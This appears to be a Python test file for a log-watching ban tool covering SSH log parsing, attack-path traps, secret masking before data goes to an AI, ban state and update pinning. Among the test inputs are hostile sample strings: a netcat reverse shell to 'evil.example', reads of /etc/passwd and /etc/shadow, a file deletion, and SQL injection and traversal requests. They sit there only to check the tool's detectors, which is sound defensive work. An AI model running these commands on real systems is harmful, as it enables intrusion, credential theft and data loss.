"""Regression tests for the 2.0.3 security review (B-01 ... B-17)."""
import json
import os
import subprocess
import sys
import tempfile
import unittest
from datetime import datetime, timedelta
from unittest import mock

from nobetci import ai, audit, cloudflare_ips, db, firewall, ipcheck, logs, pipeline, rules, telegram, updater
from nobetci.actions import Actions
from nobetci.bot import Bot
from nobetci.cli import config_problems
from tests.helpers import TempDirMixin, access_line, make_config

_REAL_RELOAD = firewall._reload_nginx  # TempDirMixin replaces it in every test


def detect(access=(), auth=(), **cfg):
    batch = logs.Logs(since=datetime.now(), access=list(access), auth=list(auth))
    return [(d.rule_id, d.ip) for d in rules.apply(batch, make_config("/tmp", **cfg))]


class SshSourceTest(unittest.TestCase):
    """B-01: the user name must not choose whose address is counted."""

    def test_forged_from_in_user_name(self):
        line = "sshd[9]: Failed password for invalid user bob from 8.8.4.4 from 45.33.1.2 port 51234 ssh2"
        found = detect(auth=[line] * 5)
        self.assertIn(("BRUTE_FORCE_SSH", "45.33.1.2"), found)
        self.assertNotIn("8.8.4.4", [ip for _, ip in found])

    def test_forged_port_in_user_name(self):
        line = "sshd[9]: Invalid user x from 9.9.9.9 port 22 from 45.33.1.3 port 40000"
        self.assertEqual(rules.ssh_source(line), "45.33.1.3")

    def test_real_openssh_lines(self):
        self.assertEqual(rules.ssh_source(
            "sshd[1]: Failed password for root from 2a01:4f8::7 port 22 ssh2"), "2a01:4f8::7")
        self.assertEqual(rules.ssh_source(
            "sshd[1]: Invalid user admin from 45.33.1.4 port 5050"), "45.33.1.4")
        self.assertIsNone(rules.ssh_source("sshd[1]: Server listening on 0.0.0.0"))


class ScannerTest(unittest.TestCase):
    """B-08: a user agent alone gets a short ban, as one hit may be a whole NAT."""

    def test_short_ban(self):
        batch = logs.Logs(since=datetime.now(), access=[access_line("45.33.2.9", "GET / HTTP/1.1", agent="nikto")])
        found = rules.apply(batch, make_config("/tmp"))
        self.assertEqual([(d.rule_id, d.ban) for d in found], [("SCANNER", timedelta(days=1))])


class TrapPathTest(unittest.TestCase):
    """B-16: every spelling nginx serves as /.env must hit the trap."""

    def test_normalized_variants(self):
        for target in ("/.env", "//.env", "/./.env", "/a/../.env", "http://poc/.env", "/.ENV", "/%2e%65nv",
                       "/.env?x=1", "/.git//config"):
            self.assertIn("TRAP", [r for r, _ in detect(access=[access_line("45.33.2.1", f"GET {target} HTTP/1.1")])],
                          target)

    def test_ordinary_paths_are_not_traps(self):
        for target in ("/", "/env", "/blog/.environment", "/static/app.js"):
            self.assertNotIn("TRAP", [r for r, _ in detect(access=[access_line("45.33.2.2", f"GET {target} HTTP/1.1")])])

    def test_configured_paths_are_normalized_too(self):
        found = detect(access=[access_line("45.33.2.3", "GET /secret/x HTTP/1.1")], TRAP_PATHS="//Secret/./")
        self.assertIn(("TRAP", "45.33.2.3"), found)

    def test_bad_trap_ban_does_not_stop_the_run(self):
        found = detect(access=[access_line("45.33.2.4", "GET /.env HTTP/1.1")], TRAP_BAN="30 days")
        self.assertIn(("TRAP", "45.33.2.4"), found)


class AccessFormatTest(unittest.TestCase):
    """B-17: escape=json and escape=none lines are still parsed."""

    stamp = datetime.now().astimezone().strftime("%d/%b/%Y:%H:%M:%S %z")

    def test_json_escaped_quote(self):
        line = f'45.33.3.1 - - [{self.stamp}] "GET /?q=1\\" union select 1 HTTP/1.1" 200 1 "-" "a\\"gent"'
        entry = rules.parse_access(line)
        self.assertEqual(entry["request"], 'GET /?q=1" union select 1 HTTP/1.1')
        self.assertEqual(entry["agent"], 'a"gent')
        self.assertIn(("SQL_INJECTION", "45.33.3.1"), detect(access=[line]))

    def test_bare_quote(self):
        line = f'45.33.3.2 - - [{self.stamp}] "GET /?q=" union select 1 HTTP/1.1" 200 1 "-" "sqlmap/1.7"'
        self.assertEqual(rules.parse_access(line)["agent"], "sqlmap/1.7")
        found = {r for r, _ in detect(access=[line])}
        self.assertTrue({"SQL_INJECTION", "SCANNER"} <= found)

    def test_default_escape_is_unchanged(self):
        line = f'45.33.3.3 - - [{self.stamp}] "GET /?q=\\x22x HTTP/1.1" 200 1 "-" "Mozilla"'
        self.assertEqual(rules.parse_access(line)["request"], 'GET /?q="x HTTP/1.1')

    def test_windows_traversal_backslashes_are_kept(self):
        line = f'45.33.3.4 - - [{self.stamp}] "GET /..\\..\\..\\win.ini HTTP/1.1" 404 1 "-" "x"'
        self.assertIn(("PATH_TRAVERSAL", "45.33.3.4"), detect(access=[line]))


class MaskTest(unittest.TestCase):
    """B-04: secrets and addresses never reach a remote AI."""

    def test_secrets(self):
        for text, secret in [('password="hunter2"', "hunter2"), ("access_token=abc123", "abc123"),
                             ("refresh_token=r1x", "r1x"), ("client_secret=cs9", "cs9"), ("session=sid9", "sid9"),
                             ('{"password": "pw1"}', "pw1"), ("Authorization: Basic dXNlcjpwYXNz", "dXNlcjpwYXNz"),
                             ("Cookie: sid=abc", "abc"), ("x-api-key: k123", "k123"),
                             ("jwt eyJhbGciOi.eyJzdWIiOi.sig", "eyJzdWIiOi"), ("PHPSESSID=zz9", "zz9")]:
            self.assertNotIn(secret, ai.mask(text), text)

    def test_addresses(self):
        for text, secret in [("alice%40example.com", "alice"), ("alice@example.com", "alice"),
                             ("fe80::1", "fe80::1"), ("2a00::1", "2a00::1"), ("2a01:4f8:1:2::7", "2::7")]:
            self.assertNotIn(secret, ai.mask(text), text)

    def test_ordinary_text_survives(self):
        text = "Dec 27 19:36:56 host sshd[1]: pam_unix(sshd:session): session opened for user root"
        self.assertEqual(ai.mask(text), text)

    def test_ai_needs_https_unless_local(self):
        self.assertTrue(ai.transport_ok("https://api.groq.com/openai/v1"))
        self.assertTrue(ai.transport_ok("http://127.0.0.1:11434/v1"))
        self.assertTrue(ai.transport_ok("http://localhost:11434/v1"))
        self.assertFalse(ai.transport_ok("http://10.0.0.5:11434/v1"))
        self.assertFalse(ai.transport_ok("http://ai.example.com/v1"))
        config = make_config("/tmp", AI_PROVIDER="openai", AI_BASE_URL="http://ai.example.com/v1", AI_API_KEY="k")
        self.assertFalse(ai.AI(config).enabled)


class CloudflareFeedTest(unittest.TestCase):
    """B-06: a broken or hostile feed never reaches set_real_ip_from."""

    def test_known_ranges_pass(self):
        self.assertEqual(len(cloudflare_ips.validate(ipcheck.CLOUDFLARE_RANGES)), len(ipcheck.CLOUDFLARE_RANGES))

    def test_bad_feeds_are_rejected(self):
        good = list(ipcheck.CLOUDFLARE_RANGES)
        for bad in (good + ["0.0.0.0/0"], good + ["::/0"], good + ["10.0.0.0/8"], good + ["127.0.0.0/8"],
                    good + ["fe80::/16"], ["10.0.0.0/8"] * 20, good[:5] + good[15:], good + ["x"],
                    [f"{i}.0.0.0/8" for i in range(1, 60)] + good[15:]):
            with self.assertRaises(RuntimeError):
                cloudflare_ips.validate(bad)

    def test_duplicates_are_dropped(self):
        self.assertEqual(len(cloudflare_ips.validate(ipcheck.CLOUDFLARE_RANGES * 2)), len(ipcheck.CLOUDFLARE_RANGES))

    def test_refresh_writes_nothing_on_a_bad_feed(self):
        with tempfile.TemporaryDirectory() as tmp, \
                mock.patch("nobetci.net.get_text", side_effect=["0.0.0.0/0", "::/0"]):
            path = os.path.join(tmp, "cf.conf")
            with self.assertRaises(RuntimeError):
                cloudflare_ips.refresh(path)
            self.assertFalse(os.path.exists(path))


class AiOutputTest(unittest.TestCase):
    """B-07: commands are hidden in every field the AI writes."""

    def test_commands_are_caught(self):
        for bad in ("nc evil.example 4444 -e sh", "cat /etc/passwd", "rm /etc/passwd", "ssh attacker@evil.example",
                    "systemctl stop nginx", "echo X > /var/www/html/index.html", "scp x root@1.2.3.4:/",
                    "kill 1234", "${IFS}"):
            self.assertTrue(pipeline.command_like(bad), bad)

    def test_prose_is_kept(self):
        for ok in ("Nginx loglarında 404 > 100 istek", "Bu IP son bir saatte 30 deneme yaptı",
                   "SSH erişimini kontrol et", "Severity is HIGH; 5 failed logins"):
            self.assertFalse(pipeline.command_like(ok), ok)

    def test_safe_text_hides_lines(self):
        text = pipeline.safe_ai_text("ok line\ncat /etc/shadow\nlast", "[hidden]")
        self.assertEqual(text, "ok line\n[hidden]\nlast")


class TelegramFitTest(unittest.TestCase):
    """B-09: a long message is cut without breaking its HTML."""

    def test_entity_and_tags_survive(self):
        text = "<b>title</b>\n<pre>" + "a" * 3955 + "&amp;&amp;&amp;" + "b" * 100 + "</pre>"
        out = telegram.fit(text)
        self.assertLessEqual(len(out), telegram.LIMIT)
        self.assertTrue(out.endswith("</pre>"))
        self.assertNotRegex(out, r"&[a-z]*…")

    def test_half_tag_is_dropped(self):
        out = telegram.fit("x" * 3958 + "<code>y</code>" + "z" * 100)
        self.assertNotIn("<cod…", out)
        self.assertNotIn("<code", out[-10:])

    def test_short_text_is_untouched(self):
        self.assertEqual(telegram.fit("<b>hi</b>"), "<b>hi</b>")


class PipelineDeliveryTest(TempDirMixin, unittest.TestCase):
    """B-09: alerts are capped and kept when Telegram is down."""

    def setUp(self):
        super().setUp()
        self.config = make_config(self.tmp)
        os.makedirs(self.config["STATE_DIR"])

    def test_outbox_keeps_and_retries(self):
        tg = mock.Mock()
        tg.send.return_value = None
        left = pipeline.deliver(tg, [("one", None), ("two", None)], self.config["STATE_DIR"])
        self.assertEqual([t for t, _ in left], ["one", "two"])
        sent = []
        tg.send.side_effect = lambda text, buttons=None: sent.append(text) or 1
        self.assertEqual(pipeline.deliver(tg, [("three", None)], self.config["STATE_DIR"]), [])
        self.assertEqual(sent, ["one", "two", "three"])
        self.assertFalse(os.path.exists(os.path.join(self.config["STATE_DIR"], "outbox.json")))

    def test_outbox_is_bounded(self):
        tg = mock.Mock()
        tg.send.return_value = None
        pipeline.deliver(tg, [(str(i), None) for i in range(200)], self.config["STATE_DIR"])
        with open(os.path.join(self.config["STATE_DIR"], "outbox.json")) as f:
            self.assertEqual(len(json.load(f)), pipeline.OUTBOX_MAX)

    def test_rule_alerts_are_capped_but_all_banned(self):
        db.init(self.config["DB_PATH"])
        with open(self.config["NGINX_ACCESS_LOG"], "w") as f:
            for i in range(15):
                f.write(access_line(f"45.33.4.{i + 1}", "GET /.env HTTP/1.1", agent="curl/8.5.0") + "\n")
        sent = []
        with mock.patch("nobetci.pipeline.Telegram") as tg, mock.patch("nobetci.logs.journal", return_value=[]):
            tg.return_value.send.side_effect = lambda text, buttons=None: sent.append(text) or 1
            pipeline.run(self.config)
        self.assertEqual(len(sent), pipeline.RULE_ALERTS_PER_RUN + 1)
        self.assertIn("+5", sent[-1])
        self.assertEqual(len(firewall.banned_ips(self.config["BLOCKLIST_PATH"])), 15)


class CloudflareBlindSpotTest(TempDirMixin, unittest.TestCase):
    """B-03: traffic from Cloudflare addresses is reported, not silently dropped."""

    def test_proxied_lines_are_kept_aside_and_warned_about(self):
        config = make_config(self.tmp)
        db.init(config["DB_PATH"])
        with open(config["NGINX_ACCESS_LOG"], "w") as f:
            f.write(access_line("104.16.1.1", "GET /?id=1 union select 1 HTTP/1.1") + "\n")
            f.write(access_line("127.0.0.1", "GET /health HTTP/1.1") + "\n")
        batch = logs.collect(config, datetime.now() - timedelta(minutes=5), ipcheck.Protection(config))
        self.assertEqual(batch.access, [])
        self.assertEqual(len(batch.proxied), 1)
        self.assertIn("VIA CLOUDFLARE", logs.ai_view(batch, ai.mask))
        sent = []
        with mock.patch("nobetci.pipeline.Telegram") as tg, mock.patch("nobetci.logs.journal", return_value=[]):
            tg.return_value.send.side_effect = lambda text, buttons=None: sent.append(text) or 1
            pipeline.run(config)
        self.assertEqual(len(sent), 1)
        self.assertIn("Cloudflare", sent[0])

    def test_real_ip_config_check(self):
        good = "set_real_ip_from 173.245.48.0/20;\nreal_ip_header CF-Connecting-IP;\n"
        self.assertEqual(firewall.real_ip_problems(good), [])
        self.assertTrue(firewall.real_ip_problems("server { listen 80; }"))
        self.assertTrue(firewall.real_ip_problems(good + "set_real_ip_from 0.0.0.0/0;\n"))


class BanStateTest(TempDirMixin, unittest.TestCase):
    """B-05 and B-13: the ban file, nginx and the database agree."""

    def setUp(self):
        super().setUp()
        self.config = make_config(self.tmp)
        db.init(self.config["DB_PATH"])
        self.actions = Actions(self.config)

    def rows(self, ip):
        with db.connect(self.config["DB_PATH"]) as conn:
            return [dict(r) for r in conn.execute("SELECT * FROM ban_log WHERE ip=? ORDER BY id", (ip,))]

    def test_os_error_during_nginx_test_restores_file(self):
        self.actions.ban("45.33.5.1", None, "x")
        with mock.patch("nobetci.firewall._reload_nginx", side_effect=OSError("nginx missing")):
            self.assertEqual(self.actions.ban("45.33.5.2", None, "x").status, "error")
            self.assertEqual(self.actions.unban("45.33.5.1").status, "error")
        self.assertEqual(firewall.banned_ips(self.config["BLOCKLIST_PATH"]), ["45.33.5.1"])
        self.assertEqual(len(self.rows("45.33.5.1")), 1)
        self.assertEqual(self.rows("45.33.5.1")[0]["active"], 1)

    def test_database_failure_undoes_the_ban(self):
        with mock.patch.object(Actions, "_record", side_effect=RuntimeError("disk full")):
            self.assertEqual(self.actions.ban("45.33.5.3", None, "x").status, "error")
        self.assertEqual(firewall.banned_ips(self.config["BLOCKLIST_PATH"]), [])

    def test_failed_reload_is_an_error(self):
        ok = mock.Mock(returncode=0, stderr="")
        bad = mock.Mock(returncode=1, stderr="Job for nginx.service failed")
        with mock.patch("nobetci.firewall.subprocess.run", side_effect=[ok, bad]):
            with self.assertRaises(firewall.FirewallError):
                _REAL_RELOAD()

    def test_parallel_writers_lose_nothing(self):
        script = (
            "import sys; sys.path.insert(0, sys.argv[1])\n"
            "from unittest import mock\n"
            "from nobetci import firewall\n"
            "with mock.patch('nobetci.firewall._reload_nginx'):\n"
            "    for i in range(25):\n"
            "        with firewall.blocklist_lock(sys.argv[2]):\n"
            "            firewall.nginx_ban(sys.argv[2], f'45.{sys.argv[3]}.0.{i}')\n")
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        procs = [subprocess.Popen([sys.executable, "-c", script, root, self.config["BLOCKLIST_PATH"], str(n)])
                 for n in (1, 2, 3)]
        for p in procs:
            self.assertEqual(p.wait(timeout=60), 0)
        self.assertEqual(len(firewall.banned_ips(self.config["BLOCKLIST_PATH"])), 75)

    def test_failed_edge_unblock_is_retried(self):
        self.actions.cloudflare = mock.Mock(enabled=True)
        self.actions.cloudflare.block.return_value = "rule1"
        self.actions.cloudflare.unblock.return_value = False
        self.actions.ban("45.33.5.4", None, "x")
        self.assertEqual(self.actions.unban("45.33.5.4").detail, "edge_pending")
        self.assertEqual(self.rows("45.33.5.4")[0]["edge_pending"], 1)
        self.actions.cloudflare.unblock.return_value = True
        self.actions.expire()
        self.assertEqual(self.rows("45.33.5.4")[0]["edge_pending"], 0)

    def test_unban_closes_only_rows_it_saw(self):
        self.actions.ban("45.33.5.5", None, "x")
        self.actions.unban("45.33.5.5")
        self.actions.ban("45.33.5.5", None, "y")
        self.assertEqual([r["active"] for r in self.rows("45.33.5.5")], [0, 1])

    def test_longer_manual_ban_extends(self):
        self.actions.ban("45.33.5.6", timedelta(hours=1), "XSS", automatic=True)
        result = self.actions.ban("45.33.5.6", timedelta(days=30), "manual")
        self.assertEqual((result.status, result.detail), ("done", "extended"))
        self.assertEqual(self.actions.ban("45.33.5.6", timedelta(days=1), "manual").status, "already")
        self.assertEqual(self.actions.ban("45.33.5.6", None, "manual").detail, "extended")
        self.assertEqual(self.actions.ban("45.33.5.6", timedelta(days=90), "manual").status, "already")
        with db.connect(self.config["DB_PATH"]) as conn:
            conn.execute("UPDATE ban_log SET expiry='2000-01-01 00:00:00' WHERE ip='45.33.5.6' AND expiry IS NOT NULL")
        self.assertEqual(self.actions.expire(), [])  # the permanent ban wins
        self.assertEqual(firewall.banned_ips(self.config["BLOCKLIST_PATH"]), ["45.33.5.6"])

    def test_automatic_repeat_does_not_extend(self):
        self.actions.ban("45.33.5.7", timedelta(hours=1), "TRAP", automatic=True)
        self.assertEqual(self.actions.ban("45.33.5.7", timedelta(days=30), "TRAP", automatic=True).status, "already")

    def test_expired_record_with_ban_still_in_file_gets_new_record(self):
        self.actions.ban("45.33.5.8", timedelta(hours=1), "x")
        with db.connect(self.config["DB_PATH"]) as conn:
            conn.execute("UPDATE ban_log SET expiry='2000-01-01 00:00:00' WHERE ip='45.33.5.8'")
        self.assertEqual(self.actions.ban("45.33.5.8", None, "permanent").status, "done")
        self.assertEqual(self.actions.expire(), [])
        self.assertEqual(firewall.banned_ips(self.config["BLOCKLIST_PATH"]), ["45.33.5.8"])


class AdminTest(TempDirMixin, unittest.TestCase):
    """B-10: in a group, only listed users may change the server."""

    def make_bot(self, **cfg):
        config = make_config(self.tmp, AI_CHAT="off", TELEGRAM_CHAT_ID="-500", **cfg)
        db.init(config["DB_PATH"])
        bot = Bot(config)
        bot.tg = mock.Mock()
        bot.sent = []
        bot.tg.send.side_effect = lambda text, buttons=None: bot.sent.append(text) or 1
        return bot

    def message(self, bot, text, user):
        bot.last_cmd = 0
        bot.on_message({"chat": {"id": -500, "type": "group"}, "from": {"id": user}, "text": text})

    def test_group_without_admin_list_cannot_ban(self):
        bot = self.make_bot()
        self.message(bot, "/ban 45.33.6.1", 42)
        self.assertEqual(firewall.banned_ips(bot.config["BLOCKLIST_PATH"]), [])
        self.assertIn("TELEGRAM_ADMIN_IDS", bot.sent[-1])
        self.message(bot, "/help", 42)  # read-only commands still work
        self.assertIn("Nöbetçi", bot.sent[-1])

    def test_only_listed_admins(self):
        bot = self.make_bot(TELEGRAM_ADMIN_IDS="7")
        self.message(bot, "/ban 45.33.6.2", 42)
        self.assertEqual(firewall.banned_ips(bot.config["BLOCKLIST_PATH"]), [])
        self.message(bot, "/ban 45.33.6.2", 7)
        self.assertEqual(firewall.banned_ips(bot.config["BLOCKLIST_PATH"]), ["45.33.6.2"])

    def test_buttons_need_an_admin(self):
        bot = self.make_bot(TELEGRAM_ADMIN_IDS="7")
        pid = bot.actions.propose("ban", "45.33.6.3", "XSS", "3600")
        query = {"id": "cb", "data": f"ok:{pid}", "from": {"id": 42},
                 "message": {"chat": {"id": -500, "type": "group"}, "message_id": 5, "text": "x"}}
        bot.on_callback(query)
        self.assertEqual(firewall.banned_ips(bot.config["BLOCKLIST_PATH"]), [])
        query["from"] = {"id": 7}
        bot.on_callback(query)
        self.assertEqual(firewall.banned_ips(bot.config["BLOCKLIST_PATH"]), ["45.33.6.3"])


def git(cwd, *args):
    return subprocess.run(["git", "-C", cwd, *args], check=True, capture_output=True, text=True).stdout.strip()


class UpdaterTest(unittest.TestCase):
    """B-02 and B-11: only the approved commit is installed, and a failed install is undone."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        tmp = self._tmp.name
        self.origin = os.path.join(tmp, "origin")
        self.app = os.path.join(tmp, "app")
        self.state = os.path.join(tmp, "state")
        os.makedirs(self.state)
        os.makedirs(self.origin)
        git(self.origin, "init", "-q", "-b", "main")
        git(self.origin, "config", "user.email", "t@t")
        git(self.origin, "config", "user.name", "t")
        self.commit("v1", "v99.0.0")
        subprocess.run(["git", "clone", "-q", self.origin, self.app], check=True)
        git(self.app, "checkout", "-q", "--detach", "v99.0.0")
        self.commit("v2", "v99.1.0")
        patcher = mock.patch.object(updater, "APP_DIR", self.app)
        patcher.start()
        self.addCleanup(patcher.stop)

    def commit(self, text, tag):
        with open(os.path.join(self.origin, "f"), "w") as f:
            f.write(text)
        git(self.origin, "add", "f")
        git(self.origin, "commit", "-q", "-m", text)
        git(self.origin, "tag", "-f", tag)

    def test_moved_tag_is_refused(self):
        updater._fetch()
        target = updater.pin("v99.1.0")
        before = git(self.app, "rev-parse", "HEAD")
        self.commit("evil", "v99.1.0")
        with mock.patch.object(updater, "_install") as install:
            with self.assertRaisesRegex(RuntimeError, "no longer points"):
                updater.apply(target, self.state)
            install.assert_not_called()
        self.assertEqual(git(self.app, "rev-parse", "HEAD"), before)

    def test_bare_tag_is_refused(self):
        with self.assertRaises(ValueError):
            updater.apply("v99.1.0", self.state)
        with self.assertRaises(ValueError):
            updater.spawn("v99.1.0")

    def test_success_records_previous(self):
        updater._fetch()
        target = updater.pin("v99.1.0")
        before = git(self.app, "rev-parse", "HEAD")
        with mock.patch.object(updater, "_install"):
            updater.apply(target, self.state)
        self.assertEqual(git(self.app, "rev-parse", "HEAD"), target.split("@")[1])
        self.assertEqual(updater.previous(self.state), f"{updater.current()}@{before}")

    def test_failed_install_rolls_back(self):
        updater._fetch()
        target = updater.pin("v99.1.0")
        before = git(self.app, "rev-parse", "HEAD")
        calls = []
        def install():
            calls.append(1)
            if len(calls) == 1:
                raise subprocess.CalledProcessError(1, "install")

        with mock.patch.object(updater, "_install", side_effect=install):
            with self.assertRaisesRegex(RuntimeError, "restored"):
                updater.apply(target, self.state)
        self.assertEqual(len(calls), 2)
        self.assertEqual(git(self.app, "rev-parse", "HEAD"), before)
        self.assertIsNone(updater.previous(self.state))


class ConfigCheckTest(unittest.TestCase):
    """B-12: typos are reported instead of silently ignored."""

    def test_bad_values(self):
        problems = config_problems(make_config("/tmp", WHITELIST="1.2.3.4,1.2.3.0/24,1.2.3.400", TRAP_BAN="30 days"))
        self.assertEqual(len(problems), 2)
        self.assertIn("1.2.3.400", problems[0])
        self.assertEqual(config_problems(make_config("/tmp", WHITELIST="1.2.3.4, 2a01::/64")), [])

    def test_config_file_must_be_root_only(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = os.path.join(tmp, "config.env")
            with open(path, "w") as f:
                f.write("A=1\n")
            os.chmod(path, 0o600)
            problems = audit.config_file_problems(path)
            if os.geteuid() != 0:
                self.assertTrue(any("owner uid" in p for p in problems))
            link = os.path.join(tmp, "link.env")
            os.symlink(path, link)
            self.assertIn("symlink", audit.config_file_problems(link))

    def test_unexpected_listeners(self):
        out = ("tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:((\"sshd\",pid=1,fd=3))\n"
               "tcp LISTEN 0 128 0.0.0.0:80 0.0.0.0:* users:((\"python3\",pid=2,fd=3))\n"
               "udp UNCONN 0 0 0.0.0.0:68 0.0.0.0:* users:((\"dhclient\",pid=3,fd=3))\n"
               "udp UNCONN 0 0 0.0.0.0:161 0.0.0.0:* users:((\"snmpd\",pid=4,fd=3))\n"
               "udp UNCONN 0 0 127.0.0.53%lo:53 0.0.0.0:* users:((\"systemd-resolve\",pid=5,fd=3))\n")
        with mock.patch("nobetci.audit._run", return_value=(0, out)):
            finding = audit.check_ports()
        self.assertFalse(finding.ok)
        self.assertEqual(finding.detail, "161/udp/snmpd, 80/tcp/python3")


if __name__ == "__main__":
    unittest.main()
